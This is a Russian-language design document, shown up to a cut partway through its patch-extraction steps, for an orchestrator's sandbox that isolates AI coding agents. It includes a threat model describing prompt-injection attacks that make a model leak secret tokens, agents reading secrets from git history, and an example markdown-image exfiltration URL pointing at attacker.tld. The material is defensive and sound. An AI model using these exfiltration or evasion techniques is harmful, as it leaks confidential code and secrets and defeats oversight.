---
title: Изоляция данных и исполнение в песочнице (Zero-Leak Sandbox)
status: approved
updated: 2026-12-31
revision: 34.16 (r34.16 / PLUG-648, ADR-0109 — §8 [new]: ссылка на режим `public` через привратника, [orchestrator.md §64](orchestrator.md); r34.15 / PLUG-522 — синхронизация комментария `PolicyRoute.trust` в §5.1 с исправленной таблицей `PROVIDER_DEFAULT_TRUST` [orchestrator.md §33.0 п.1](orchestrator.md) r34.47: `claude-code`, `codex`, `acp-devin`, `agy`, `acp-antigravity` → `trusted-cloud`, остальные и неизвестные провайдеры → `public`; r34.14 / PLUG-487, ADR-0071 — расширение §7: фиксация сопряжения с Фазой 3Б пула внешних воркеров ([orchestrator-worker-pool.md §7–§8](orchestrator-worker-pool.md), `WORKER_POOL_PROTOCOL_VERSION = 3`): монотонное самоубийство дерева процессов агента на воркере через `30 с` без продления аренды и по `worker-pool.fenceDelegation` [new] через `experimental_killProcessesWithCwdUnder({ directories: [workspacePath], graceMs: 5_000 })` [new], предварительное убийство остаточных процессов внутри `worker-pool.cleanupDelegation`, отложенная уборка офлайн-воркеров `remote_cleanup_queue` [new] в `plugins/bb-plugin-orchestrator/src/janitor.ts` и очистка по `experimental_host.deleted` в `plugins/bb-plugin-orchestrator/server.ts`; r34.13 / PLUG-486, ADR-0070 — расширение §3.2 п.1 и §7: удалённый `probeSandboxForTarget` в `plugins/bb-plugin-orchestrator/src/zero-leak-sandbox.ts` для узлов принятой копии `workerPool.nodes` через `bb.host` RPC (`worker-pool.probeSandbox`, `WORKER_POOL_PROTOCOL_VERSION = 2`) с проектным затвором `allowRemoteWorkers`, проверкой `bwrap --unshare-net` и реальной недоступности петли хоста `127.0.0.1:0`, монотонным кэшем выбора `30–60 с` + живым preflight `bypassCache: true` на допуске и локализацией сбоя одного внешнего узла без постановки глобального `route_holds`, с сохранением `ZERO_LEAK_SANDBOX_AVAILABLE = false` до реализации боевого транспорта `snapshot-sandbox` в ядре BB; r34.12 / PLUG-485, ADR-0062 — добавлен §7: разграничение и перекрёстные ссылки с песочницей `bwrap --unshare-net` пула внешних воркеров (`Remote CheckRunner`, [orchestrator-worker-pool.md](orchestrator-worker-pool.md) §1–§4) и проектный затвор `allowRemoteWorkers` в `CRITICAL_SETTINGS`; r34.11 / PLUG-460 — синхронизация §3.2 с финальной реализацией: управляющий замок `bb-sandbox-apply.lock.reclaim` на постоянном inode через ядерный `flock(LOCK_EX)` для захвата/heartbeat/освобождения и правило определения/закрепления хоста запуска `project-default` через `managed-worktree` в режиме `snapshot-sandbox`; r34.10 / PLUG-460 — программный контракт Snapshot Sandbox src/zero-leak-sandbox.ts, живой probeSandbox + независимые удержания route_holds по scope, bwrap + prlimit + маска $SANDBOX_DIR.empty 0444, блокировка targetRepoRoot в git-dir со снятием stale lock и явный отказ sandbox-rollback-incomplete, --privacy <normal|strict> и расчёт touchesConfidentialPaths по diff + свежий preSpawnGate, сохранение ZERO_LEAK_SANDBOX_AVAILABLE = false до реализации боевого транспорта snapshot-sandbox в ядре BB и провайдерах; r34.9 / PLUG-459 — программные контракты DLP Redaction Engine, Egress Response Filter, валидации симлинков и санитизации stderr §4.6, синхронизация secondaryDlpScan с обязательным readOriginalFile для существующих файлов; r34.8 / PLUG-449 — статус поэтапной реализации PLUG-449 → PLUG-459 → PLUG-460, временная блокировка orchestrator.md §33.0, умолчание trust по провайдеру PROVIDER_DEFAULT_TRUST; r34.7 / PLUG-438 — Б5 по уровню доверия, не по имени маршрута)
---

# Изоляция данных и исполнение в песочнице (Zero-Leak Sandbox)

> [!IMPORTANT] Нормативный статус
> Документ развивает требования [ADR-0035](../adr/0035-orchestrator-zero-leak-sandbox.md), устраняет 5 критических блокеров независимого аудита безопасности (тред `thr_coordinator`) и регламентирует безопасное подключение публичных и бесплатных моделей (OpenCode free, веб-Gemini/Argon) в оркестратор.

> [!NOTE] Статус реализации (`PLUG-460`, актуализировано 04.12.2026)
> Реализация Zero-Leak Sandbox в `bb-plugin-orchestrator` выполнена в 3 последовательных этапа: `PLUG-449` (выложен: матрица доверия и временная блокировка [orchestrator.md §33.0](orchestrator.md#330-временная-блокировка-public-маршрутов-на-конфиденциальных-проектах-plug-449)), `PLUG-459` (выложен: DLP Redaction Engine, Egress Response Filter, безопасное извлечение патчей и санитизация stderr, §4.6) и `PLUG-460` (текущий этап: полный асинхронный рантайм Snapshot Sandbox `src/zero-leak-sandbox.ts`, живой `probeSandbox()` + независимые удержания `route_holds` по `scope`, запуск в `bwrap --clearenv --unshare-all` + `prlimit`, возврат патчей через DLP/Egress с откатом и блокировкой, `--privacy <normal|strict>`, расчёт `touchesConfidentialPaths` по diff и свежий `preSpawnGate`, приёмочные тесты Б1–Б8, §3.2). Константа `ZERO_LEAK_SANDBOX_AVAILABLE` в `PLUG-460` остаётся `false` (приватные проекты остаются fail-closed закрыты, `publicProjects` сохраняют штатный переходный режим §33.0) до реализации отдельной задачей боевого транспорта `snapshot-sandbox` в ядре BB и провайдерах (`@get-bb/plugin-sdk`, `threads.spawn`, `provider-opencode`, `provider-web-gemini`), где цикл агента и вызовы API модели работают на хосте, а файловые/shell-инструменты исполняются внутри `bwrap` по ADR-0034 с сохранением жизненного цикла BB-треда.

---

## 1. Термины и сущности

- **Zero-Leak Sandbox:** комплексная подсистема изоляции данных и процессов, исключающая передачу конфиденциального кода, системных путей, учетных записей и истории репозитория сторонним провайдерам.
- **Snapshot Sandbox:** одноразовая среда рабочей копии, создаваемая из архива целевого коммита (`git archive`), полностью лишённая связи с родительским репозиторием `.git` хоста.
- **`confidentialPaths`:** нормативный массив glob-шаблонов защищённых путей проекта, определяемый в политике оркестратора (§2.1 / `policy.ts`, например `["src/auth/**", "secrets/**", ".env*"]`).
- **`--privacy <normal|strict>`:** флаг конфиденциальности в CLI (`bb orchestrator delegate`, `bb orchestrator enqueue`), параметрах API и полях `task_queue.payload.privacy` / метаданных раздачи:
  - `normal` (по умолчанию): задача допускает автоматический фоллбэк на публичные маршруты только при условии, что её диффы и файлы не затрагивают шаблоны `confidentialPaths`;
  - `strict`: задача принудительно требует доверенного маршрута (`trusted-local` или `trusted-cloud`) независимо от состава затронутых файлов.
- **DLP Redaction Engine:** детерминированный модуль маскирования чувствительных сущностей во входных данных (промпты, диффы, вложения) и контролируемой подстановки в выходных результатах. Охватывает как предварительную очистку входящих материалов, так и безопасную сборку исходящих диффов.
- **Sandbox Preflight Probe:** обязательная проверка доступности непривилегированных пространств имён ядра хоста при инициализации оркестратора.
- **Unmasking Oracle Attack:** класс атак, при котором злоумышленник через prompt injection или специально сформированные тесты провоцирует модель вернуть токен секрета в публичном фрагменте ответа, в результате чего наивный модуль демаскирования заменяет его на реальный секрет и запекает в коммит.
- **Route Trust Level (`route.trust`):** уровень доверия маршрута (`trusted-local`, `trusted-cloud`, `public`), определяющий допустимость работы с конфиденциальными файлами и глубину изоляции рантайма.
- **Egress Response Filter:** детерминированный фильтр исходящего ответа агента на маршрутах `trust != "trusted-local"`, нейтрализующий или отклоняющий конструкции, способные инициировать сетевой запрос к внешнему хосту при отображении ответа или применении его артефактов (§4.4).
- **Build Artifact & Lock Exclude:** нормативное исключение файлов блокировок пакетных менеджеров (`package-lock.json`, `yarn.lock`, `pnpm-lock.yaml`, `bun.lockb`, `npm-shrinkwrap.json`) и карт исходников (`*.map`) из слепка для публичных маршрутов (`trust: public`), исключающее утечку URL внутренних реестров и путей хоста (§3.1).
- **Snapshot Manifest (`$SANDBOX_DIR.manifest.json`):** структурированный манифест состава слепка (список включённых файлов, их усечённые хэши и метаданные), формируемый оркестратором только для маршрутов `trust: public` при создании Snapshot Sandbox и сохраняемый на хосте ВНЕ смонтированного каталога песочницы (не монтируется в `/workspace`, агенту недоступен: нет прав ни на чтение, ни на запись); фиксирует также параметры изоляции, правила и фактически исключённые артефакты (lock-файлы, source maps, конфиденциальные пути) (§3.1).
- **Host Topology & Stderr Sanitization (Вектор 6):** обязательная процедура очистки стандартного потока ошибок (stderr), консольного вывода и сообщений об ошибках процессов песочницы от абсолютных путей хоста, системных каталогов и секретов до записи в журнал событий и передачи в ответе (§4.5).

---

## 2. Модель угроз и векторы утечек

| Вектор утечки | Механизм в наивной схеме | Решение Zero-Leak Sandbox |
|---|---|---|
| **Git Object Store & History (Блокер 1)** | `git worktree` хранит ссылку на общий `.git`. Агент вызывает `git log -p --all`, `git reflog`, `git rev-list --objects`, читая удалённые секреты, конфиденциальные файлы и метаданные авторов (`git log --format="%an %ae"`). | **Snapshot Sandbox:** разворачивание чистого tar-слепка (`git archive`) в изолированный каталог с одноразовым `git init`. Физическое отсутствие родительского `.git`. |
| **Runtime Traversal `confidentialPaths` (Блокер 2)** | `confidentialPaths` проверяется только на старте. Во время выполнения агент читает файлы секретных модулей напрямую через `read_file` или `bash`. | **Mount Masking & Archive Exclusion:** файлы `confidentialPaths` исключаются из архива слепка и принудительно перекрываются точками монтирования: файл → `--ro-bind "$SANDBOX_DIR.empty"` (пустой 0-байтовый read-only файл `0444` вне песочницы), каталог → `--tmpfs`. |
| **Синтаксический слом и Unmasking Oracle (Блокер 3)** | Кириллические скобочные маркеры `[скрыто: <тип>]` ломают парсеры JSON/YAML/URL и `git apply`. Слепая подстановка запекает секреты из prompt injection в репозиторий. | **RFC ASCII-маски и One-Way Context Unmasking:** стандартизированные идентификаторы (`host-N.bb-mask.internal`, `198.51.100.N`, `__BB_REDACTED_SECRET_NNN__`). Подстановка секретов разрешена ТОЛЬКО в неизменённых строках `' '` и удалениях `'-'`. Строгий отказ сдачи при наличии токенов в `'+'` или отчёте. |
| **Утечки окружения хоста и DoS (Блокер 4)** | bwrap без `--clearenv` передаёт переменные окружения родителя (`BB_THREAD_ID`, ключи API). Неограниченный `bash` запускает fork-бомбу. На ядрах с запретом userns запуск падает. | **Bubblewrap Sandbox, Preflight и prlimit:** обязательный `--clearenv`, полный сетевой карантин и изоляция (`--unshare-all`), боевой Sandbox Preflight Probe, исключение `/etc/resolv.conf`, лимит `prlimit --nproc=64 --as=4294967296 --cpu=1200` (4 GiB, 20 мин CPU) внутри песочницы, валидация симлинков. |
| **Автоматический даунгрейд приватности (Блокер 5)** | При сбое доверенных провайдеров задача молча уходит на публичные бесплатные маршруты. | **Принцип Fail-Closed:** задачи с `--privacy strict` или затрагивающие `confidentialPaths` при недоступности доверенных маршрутов блокируются (`status: blocked`), фоллбэк на public запрещён. |
| **Эксфильтрация через ответ модели (Вектор 3)** | Скомпрометированная публичная модель встраивает в текст ответа или отчёта автозагружаемый внешний ресурс (`![img](https://attacker.tld/collect?<данные>)`, `<img>`, `<iframe>`) либо активный сетевой вызов; рендер ответа в UI или просмотр записанных артефактов молча инициирует запрос к серверу злоумышленника с данными в URL. | **Egress Response Filter (§4.4):** детерминированная проверка ответа **ДО отображения и ДО применения диффа**, после демаскирования §4.2: в тексте ответа внешние URL автозагружаемых ресурсов и ссылок с данными заменяются плейсхолдером `__BB_EGRESS_BLOCKED_URL_${NNN}__`; автозагружаемые конструкции и запрещённые схемы в `'+'`-строках `patch.diff` (плюс ссылки с данными в рендеримых документах на `public`) и активные сетевые вызовы в теле ответа вне диффа — строгий отказ `egress-violation` с записью причины в журнал. |
| **Служебные файлы сборки и кэши (Вектор 4)** | В слепок попадают lock-файлы (`package-lock.json`, `yarn.lock`, `pnpm-lock.yaml`), раскрывающие URL внутренних корпоративных registry; source maps (`*.js.map`, `*.css.map`, `*.map`), раскрывающие пути хоста и закрытые исходники; монтирование кэшей (`~/.npm`) передаёт модели полный список пакетов хоста. | **Lock & Sourcemap Exclusion, No-Cache Mounting, Snapshot Manifest:** для маршрутов `trust: public` слепок при формировании через `git archive` исключает lock-файлы (pathspec-exclude по фиксированному списку) и source maps (glob `*.map`); каталоги кэшей пакетных менеджеров (`~/.npm`, `~/.yarn`, `~/.pnpm-store`, `~/.cache`) не монтируются; перечень исключений и фактически отфильтрованные артефакты фиксируются в манифесте слепка вне песочницы (`$SANDBOX_DIR.manifest.json`). |
| **Side-channel в манифесте слепка и stderr (Вектор 6)** | Манифест слепка и stderr процессов на публичном маршруте раскрывают внутреннюю топологию хоста: абсолютные пути файловой системы хоста (`/home/ubuntu/...`, `/tmp/bb-sandbox-...`), полные 64-символьные sha256-хэши, точные размеры файлов, позволяющие восстановить версии закрытых зависимостей по базам хэшей, и внутренние стектрейсы ошибок хоста. | **Санитизация манифеста и stderr (§3.1, §4.5):** для маршрутов `trust: public` манифест содержит исключительно относительные пути от корня песочницы `/workspace` и усечённые хэши (`shortHash`, 12 hex-символов), без абсолютных путей хоста и метаданных UID/GID. Вывод stderr и сообщения об ошибках проходят обязательную санитизацию (абсолютные пути хоста → относительные пути или DLP-маски `[path]`, секреты → `__BB_REDACTED_SECRET_*__`, безопасный лимит длины 2000 символов) ДО фиксации в журнале событий `events` и ответе. |

---

## 3. Архитектура песочницы Snapshot Sandbox

### 3.1. Жизненный цикл одноразового слепка

1. **Создание слепка и фильтрация служебных файлов сборки (Вектор 4):**
   - Для задачи с базовым коммитом `<base-sha>` оркестратор генерирует временный каталог песочницы:
     `SANDBOX_DIR="/tmp/bb-sandbox-${taskKey}-${runId}"`
   - Для маршрутов с `trust: "public"` формируется комплексный перечень pathspec-исключений `:(exclude)` и tar excludes:
     1) **Конфиденциальные пути:** пути из `confidentialPaths` (`:(exclude)<confidential_glob>`).
     2) **Файлы блокировок зависимостей (lock-файлы):** фиксированный список `package-lock.json`, `yarn.lock`, `pnpm-lock.yaml`, `bun.lockb`, `npm-shrinkwrap.json` (в корне и во всех вложенных каталогах: `:(exclude)package-lock.json`, `:(exclude)*/package-lock.json`, `:(exclude)yarn.lock`, `:(exclude)*/yarn.lock`, `:(exclude)pnpm-lock.yaml`, `:(exclude)*/pnpm-lock.yaml`, `:(exclude)bun.lockb`, `:(exclude)*/bun.lockb`, `:(exclude)npm-shrinkwrap.json`, `:(exclude)*/npm-shrinkwrap.json`). Исключение предотвращает утечку URL внутренних корпоративных registry (например `https://npm.corp.internal/...`) и структуры приватных пакетов.
     3) **Сборочные карты кода (source maps):** glob-шаблон `*.map` (`:(exclude)*.map`, `:(exclude)*/*.map`). Исключение предотвращает утечку абсолютных путей хоста сборки (`/home/.../work/...`) и оригинальных исходных текстов.
   - Экспорт снимка в песочницу:
     ```bash
     LOCK_AND_MAP_EXCLUDES=(
       ":(exclude)package-lock.json" ":(exclude)*/package-lock.json"
       ":(exclude)yarn.lock" ":(exclude)*/yarn.lock"
       ":(exclude)pnpm-lock.yaml" ":(exclude)*/pnpm-lock.yaml"
       ":(exclude)bun.lockb" ":(exclude)*/bun.lockb"
       ":(exclude)npm-shrinkwrap.json" ":(exclude)*/npm-shrinkwrap.json"
       ":(exclude)*.map" ":(exclude)*/*.map"
     )
     git archive --format=tar <base-sha> -- . "${EXCLUDE_CONFIDENTIAL_ARGS[@]}" "${LOCK_AND_MAP_EXCLUDES[@]}" | tar -xf - -C "$SANDBOX_DIR"
     ```
   - **Физическая санитарная доочистка:** если путь из `confidentialPaths`, lock-файл или `*.map` всё же попал в каталог `$SANDBOX_DIR`, он принудительно удаляется до старта процессов:
     `rm -rf "$SANDBOX_DIR/<path>"` и
     `find "$SANDBOX_DIR" -type f \( -name "package-lock.json" -o -name "yarn.lock" -o -name "pnpm-lock.yaml" -o -name "bun.lockb" -o -name "npm-shrinkwrap.json" -o -name "*.map" \) -delete`
   - **Манифест слепка (`$SANDBOX_DIR.manifest.json`):** оркестратор формирует машинно-читаемый манифест слепка и сохраняет его **СТРОГО ВНЕ** каталога песочницы `$SANDBOX_DIR` (например, `$SANDBOX_DIR.manifest.json` рядом или в служебной директории запуска оркестратора на хосте). Манифест не монтируется в bind-mount `/workspace` песочницы; агент полностью изолирован от файла (нет прав ни на чтение, ни на запись). Это гарантирует, что агент не может прочитать немаскированный `taskKey`, реальный `baseSha` и список `confidentialPaths` (предотвращая раскрытие имён защищённых модулей), а также исключает удаление или подмену манифеста агентом, сохраняя достоверность данных аудита. В манифесте фиксируются как правила фильтрации (`patterns`), так и фактически обнаруженные и отсечённые пути (`matchedPaths`) с нормативным указанием причин исключения (`reason`):
     ```json
     {
       "version": "1.0",
       "taskKey": "PLUG-366",
       "baseSha": "<base-sha>",
       "trust": "public",
       "createdAt": "2026-11-21T00:00:00.000Z",
       "excludes": [
         {
           "category": "confidentialPaths",
           "reason": "confidential-path",
           "patterns": ["src/auth/**", "secrets/**"],
           "matchedPaths": ["src/auth/secret.ts", "secrets/keys/prod.pem"]
         },
         {
           "category": "lockFiles",
           "reason": "build-artifact-leak-prevention",
           "patterns": ["package-lock.json", "yarn.lock", "pnpm-lock.yaml", "bun.lockb", "npm-shrinkwrap.json"],
           "matchedPaths": ["package-lock.json", "packages/sub/yarn.lock", "pnpm-lock.yaml"]
         },
         {
           "category": "sourceMaps",
           "reason": "build-artifact-leak-prevention",
           "patterns": ["*.map"],
           "matchedPaths": ["dist/bundle.js.map", "src/app.ts.map"]
         },
         {
           "category": "caches",
           "reason": "build-cache-leak-prevention",
           "patterns": [".pytest_cache", ".mypy_cache", ".next", "node_modules/.cache"],
           "matchedPaths": []
         }
       ],
       "noMountCaches": ["~/.npm", "~/.cache", "~/.yarn", "~/.pnpm-store"]
     }
     ```
   - Конфигурационные файлы пакетных менеджеров (`.npmrc`, `.yarnrc.yml`), содержащие токены приватных реестров, не удаляются (что вызвало бы ошибку `git apply` в соседних строках контекста), а проходят in-place замену: значения токенов заменяются масками `__BB_REDACTED_SECRET_*__` с обязательной регистрацией пар `токен -> маска` в `DLP_MAP` задачи, сохраняя структуру строк. Файлы секретов `.env`, `.env.local`, `.env.production` (за исключением шаблонов вроде `.env.example`, если они явно не включены в `confidentialPaths`), кэши `.pytest_cache`, `.mypy_cache`, `.next`, `node_modules/.cache` зачищаются.
   - **Манифест состава слепка (Snapshot Manifest) для `trust: "public"` (Вектор 6):**
     При формировании слепка оркестратор формирует структурированный манифест состава файлов (`snapshot-manifest.json`):
     - **Расположение на хосте (Host-side):** манифест сохраняется **СТРОГО ВНЕ** каталога `$SANDBOX_DIR` (например, `$SANDBOX_DIR.manifest.json` рядом со слепком либо в служебной директории запуска оркестратора на хосте) и не монтируется в `/workspace`. Агент не имеет прав ни на чтение, ни на запись манифеста: это исключает раскрытие имён `confidentialPaths` и подмену данных аудита.
     - **Область применения:** манифест формируется только для маршрутов `trust: "public"`. На доверенных маршрутах (`trusted-local`/`trusted-cloud`) `snapshot-manifest.json` не создаётся — аудит состава слепка ведётся по рабочему каталогу хоста с полными путями и хэшами.
     - **Относительные пути:** манифест содержит исключительно относительные пути файлов относительно корня песочницы `/workspace` (например `src/index.ts`, `package.json`). Любые абсолютные пути файловой системы хоста (`/home/ubuntu/...`, `/tmp/bb-sandbox-...`) строго запрещены — они отсекаются или нормализуются до корня песочницы.
     - **Усечённые хэши (Truncated Hashes):** контрольные суммы файлов фиксируются исключительно в виде усечённых хэшей (`shortHash` — первые 12 шестнадцатеричных символов sha256), исключая возможность идентификации закрытых файлов и версий приватных зависимостей по глобальным базам хэшей и rainbow tables.
     - **Нормализация метаданных хоста:** в манифест для публичных маршрутов не включаются идентификаторы UID/GID хоста, реальные временные метки создания/модификации файлов (mtime/ctime нормализуются к эпохе `1970-01-01T00:00:00Z` или фиксированной метке базового коммита), а размеры файлов квантуются либо скрываются, исключая восстановление топологии хоста через побочные каналы.
     - **Секция исключений:** перечень исключённых файлов (`confidentialPaths`, lock-файлы, source maps, `.env*`) указывается в секции `exclusions` манифеста исключительно в виде относительных glob-шаблонов без раскрытия абсолютных путей хоста.

2. **Инициализация одноразового Git и host-owned эталонного `.git`:**
   - Внутри `$SANDBOX_DIR` выполняется (до запуска агента):
     ```bash
     git -C "$SANDBOX_DIR" init -q
     git -C "$SANDBOX_DIR" config user.name "BB Sandbox Agent"
     git -C "$SANDBOX_DIR" config user.email "sandbox@localhost"
     git -C "$SANDBOX_DIR" add -A
     git -C "$SANDBOX_DIR" commit -q -m "sandbox root snapshot"
     # Host-owned копия эталонного .git строго ВНЕ $SANDBOX_DIR (не монтируется в /workspace, агенту недоступна)
     cp -a "$SANDBOX_DIR/.git" "$SANDBOX_DIR.git-ref"
     ```
   - Репозиторий песочницы содержит ровно одну ревизию. Команды инспекции истории безопасны. Агент может свободно работать с `$SANDBOX_DIR/.git` внутри песочницы, но host-side конвейер извлечения патча (шаг 4) **никогда не читает и не исполняет** `.git` из `$SANDBOX_DIR`, используя исключительно недоступный агенту `$SANDBOX_DIR.git-ref`.

3. **Sandbox Preflight Probe и запуск в Bubblewrap:**
   - **Боевая Preflight-проверка:** при старте плагина оркестратора и перед раздачей на маршрут `trust: "public"` оркестратор проверяет работоспособность пространств имён ядра единым каноническим набором параметров (`--ro-bind /lib64 /lib64` добавляется только при наличии `/lib64` на хосте):
     ```bash
     bwrap --unshare-all --die-with-parent --ro-bind /usr /usr --ro-bind /bin /bin --ro-bind /lib /lib [--ro-bind /lib64 /lib64] --proc /proc --dev /dev -- true
     ```
     Флаг `--unshare-all` включает изоляцию всех пространств имён (включая User и Network namespaces). Команда верифицирует создание User namespace (запись в `uid_map` / `gid_map`) и сетевую изоляцию (loopback `lo`).
     Если на хосте ограничены непривилегированные пользовательские пространства имён (например, `kernel.apparmor_restrict_unprivileged_userns = 1` в Ubuntu 24.04+) **И** бинарник `bwrap` не имеет установленного `setuid`-бита (`chmod u+s /usr/bin/bwrap`), либо нарушена сетевая изоляция (`Failed RTM_NEWADDR`):
     - Маршрут помечается как `sandbox-unavailable`. Запись о блокировке регистрируется в таблице `route_holds` с отдельным назначением `scope = "sandbox"` (независимый составной первичный ключ `(quota_group, scope)` в SQLite) через `store.hold(routeKey, Date.now() + 86400000, "sandbox-unavailable: unprivileged userns or network namespace restricted", "sandbox")` — это гарантирует, что сбой песочницы никогда не перезаписывает активное квотное удержание (`scope = "quota"`) и его исходный TTL даже при совпадении ключа маршрута.
     - Для безопасного снятия удержания интерфейс хранилища расширяется префиксным методом `store.unhold(routeKey: string, reasonPrefix: string, scope?: "quota" | "sandbox"): boolean` (`DELETE FROM route_holds WHERE quota_group = ? AND reason LIKE ? [AND scope = ?]`, обязательный непустой `reasonPrefix`; при снятии `sandbox-unavailable:` удаляется строго `scope = "sandbox"`, никогда не затрагивая `scope = "quota"`). При перезапуске плагина и перед каждым `public`-запуском оркестратор выполняет живой асинхронный `probeSandbox()` (без кэширования успешного результата); при успехе вызывается `store.unhold(routeKey, SANDBOX_UNAVAILABLE_REASON_PREFIX, "sandbox")`, немедленно разблокируя маршрут до истечения суточного TTL без сброса квотных удержаний.
     - Ошибки вида `"bwrap: setting up uid map: Permission denied"` и `"loopback: Failed RTM_NEWADDR"` входят в состав системных `BUILTIN_UNAVAILABLE_PATTERNS`.
     - Задачи исполнителя на этом маршруте не стартуют на голом хосте, а немедленно переводятся в `blocked` (Fail-Closed).
   - **Запрет подмены `--unshare-all`:** использование полного флага `--unshare-all` является строгим требованием безопасности. Подмена его набором выборочных флагов (например, только `--unshare-net` и `--unshare-pid`) **категорически запрещена**: User namespace изолирует UID/GID и гарантирует свежий локальный счётчик ucounts для `prlimit --nproc=64`. Исключение флага User namespace приводит к падению с ошибкой `EAGAIN` при старте из-за фоновых процессов хоста.
   - При успешном preflight агент и его дочерние инструменты запускаются внутри изолированного окружения:
     ```bash
     bwrap \
       --clearenv \
       --unshare-all \
       --die-with-parent \
       --ro-bind /usr /usr \
       --ro-bind /bin /bin \
       --ro-bind /lib /lib \
       --ro-bind /lib64 /lib64 \
       --ro-bind /etc/alternatives /etc/alternatives \
       --proc /proc \
       --dev /dev \
       --tmpfs /tmp \
       --tmpfs /var/tmp \
       --bind "$SANDBOX_DIR" /workspace \
       --chdir /workspace \
       --setenv HOME /tmp \
       --setenv PATH /usr/local/bin:/usr/bin:/bin \
       --setenv BB_SANDBOX "1" \
       <точки_монтирования_confidentialPaths> \
       -- prlimit --nproc=64 --as=4294967296 --cpu=1200 -- <команда_агента>
     ```
   - **Лимиты ресурсов внутри песочницы:** утилита `prlimit --nproc=64 --as=4294967296 --cpu=1200` (4 GiB виртуальной памяти, 64 процесса, 1200 секунд CPU) накладывается **СТРОГО ВНУТРИ** песочницы на команду агента. Это исключает падение с ошибкой `EAGAIN` при старте, возникающее, если накладывать лимит снаружи на процесс `bwrap` при большом числе фоновых процессов пользователя хоста.
   - **Подготовка mountpoint:** для путей из `confidentialPaths` оркестратор предварительно раскрывает glob-шаблоны по списку файлов базового коммита (`git ls-files <base-sha> -- <glob>`) и каталогов верхнего уровня, а также создаёт пустой 0-байтовый read-only regular-файл `"$SANDBOX_DIR.empty"` (`chmod 0444`, строго вне `$SANDBOX_DIR`, удаляется в `destroySnapshotSandbox`). Для каждого разрешённого пути перед запуском bwrap гарантируется существование целевого файла (`mkdir -p $(dirname ...) && touch ...`) или директории (`mkdir -p ...`), сохраняя список фактически созданных временных плейсхолдеров строго в виде **относительных** путей внутри слепка в массиве `CREATED_PLACEHOLDERS` (`CREATED_PLACEHOLDERS+=("$targetPath")`):
     - если путь в репозитории — файл: `--ro-bind "$SANDBOX_DIR.empty" /workspace/<confidentialPath>` (использование regular-файла `0444` вместо `/dev/null` обязательно: `bwrap --ro-bind` устанавливает флаг `MS_NODEV`, из-за чего чтение char-устройства `/dev/null` завершается `Permission denied` / exit 1, тогда как пустой файл `0444` гарантирует прямое чтение с exit 0 и ровно 0 байт и `Read-only file system` при записи);
     - если путь в репозитории — каталог: `--tmpfs /workspace/<confidentialPath>`
   - Замечание: файл `/etc/resolv.conf` **НЕ пробрасывается**, так как сеть отключена (`--unshare-all`), а его содержимое раскрывает IP-адреса локальных DNS-серверов хоста.
   - **Запрет монтирования кэшей пакетных менеджеров хоста:** каталоги пользовательских кэшей на хосте (`~/.npm`, `~/.cache`, `~/.yarn`, `~/.pnpm-store`, `~/.cargo/registry`, `~/.cache/pip`) **СТРОГО НЕ МОНТИРУЮТСЯ** в песочницу (никаких точек `--ro-bind` или `--bind` для каталогов кэшей пользователя). Это исключает утечку перечня всех установленных пакетов и версий в проектах хоста. В песочнице переменная `HOME` устанавливается в изолированную временную директорию `--setenv HOME /tmp`, использующую память tmpfs (`--tmpfs /tmp`).

4. **Извлечение, очистка и применение результата:**
   - По завершении хода оркестратор выполняет весь pipeline извлечения патча (`clean`, `add`, `diff`) **строго против host-owned `--git-dir="$SANDBOX_DIR.git-ref"`** с изолированной конфигурацией Git (агентский `$SANDBOX_DIR/.git` и его `.git/config`/`hooks`/`fsmonitor` **никогда не используются** на хосте), и записывает патч **строго вне** writable sandbox (`$SANDBOX_DIR.patch.diff`):
     ```bash
     SAFE_GIT=(
       env GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL=/dev/null
       git --git-dir="$SANDBOX_DIR.git-ref" --work-tree="$SANDBOX_DIR"
       -c core.fsmonitor=false -c core.hooksPath=/dev/null -c core.pager=cat
       -c diff.external= -c diff.renames=false
     )

     # 1. Покомпонентная lstat-верификация плейсхолдеров confidentialPaths СТРОГО ДО любого host-side pipeline!
     # Host-side `rm -rf "$SANDBOX_DIR/$placeholder"` КАТЕГОРИЧЕСКИ ЗАПРЕЩЁН: агент мог переименовать
     # родительский каталог mountpoint и подменить его симлинком наружу.
     # Каждый сегмент пути из CREATED_PLACEHOLDERS проверяется через verifySandboxPlaceholders (lstat без
     # следования по симлинкам); наличие симлинка в любом компоненте немедленно даёт fail-closed отказ
     # `sandbox-placeholder-traversal` до запуска clean/add/diff.
     # Сами плейсхолдеры не удаляются покомпонентно: они отсекаются pathspec-исключением ниже
     # и уничтожаются только целиком при удалении корня $SANDBOX_DIR.

     # 2. Безопасная очистка только игнорируемых артефактов сборки и кэшей
     # Флаг -X гарантирует удаление ТОЛЬКО файлов и директорий, подпадающих под .gitignore
     # (node_modules, .venv, __pycache__, кэши тестов). Закоммиченные файлы (например dist/bundle.js)
     # и созданные агентом новые исходные файлы не затрагиваются!
     "${SAFE_GIT[@]}" clean -fdX

     # 3. Инициализация и формирование массива pathspec-исключений для confidentialPaths, CREATED_PLACEHOLDERS, .git, lock-файлов, source maps и артефактов
     CONFIDENTIAL_PATHS=("${POLICY_CONFIDENTIAL_PATHS[@]}")
     EXCLUDE_CONFIDENTIAL_ARGS=(":(exclude).git" ":(exclude).git/**")
     for p in "${CONFIDENTIAL_PATHS[@]}"; do
       EXCLUDE_CONFIDENTIAL_ARGS+=(":(exclude)$p")
     done
     for p in "${CREATED_PLACEHOLDERS[@]}"; do
       EXCLUDE_CONFIDENTIAL_ARGS+=(":(exclude)$p")
     done
     # Защита от раздутия патча артефактами в корне и вложенных пакетах монорепозитория
     EXCLUDE_CONFIDENTIAL_ARGS+=(
       ":(exclude)node_modules" ":(exclude)*/node_modules"
       ":(exclude).venv" ":(exclude)*/.venv"
       ":(exclude)__pycache__" ":(exclude)*/__pycache__"
       ":(exclude)*.pyc"
       ":(exclude)package-lock.json" ":(exclude)*/package-lock.json"
       ":(exclude)yarn.lock" ":(exclude)*/yarn.lock"
       ":(exclude)pnpm-lock.yaml" ":(exclude)*/pnpm-lock.yaml"
       ":(exclude)bun.lockb" ":(exclude)*/bun.lockb"
       ":(exclude)npm-shrinkwrap.json" ":(exclude)*/npm-shrinkwrap.json"
       ":(exclude)*.map" ":(exclude)*/*.map"
     )

     # 4. Регистрация untracked-файлов без принудительного флага -f
     # Флаг -f исключён: он втаскивал бы игнорируемые деревья и кэши в патч.
     # Регистрация уважает .gitignore и исключает .git, confidentialPaths, lock-файлы и source maps.
     "${SAFE_GIT[@]}" add -AN -- . "${EXCLUDE_CONFIDENTIAL_ARGS[@]}"

     # 5. Снятие диффа в неизменяемом каноническом виде строго ВНЕ writable sandbox
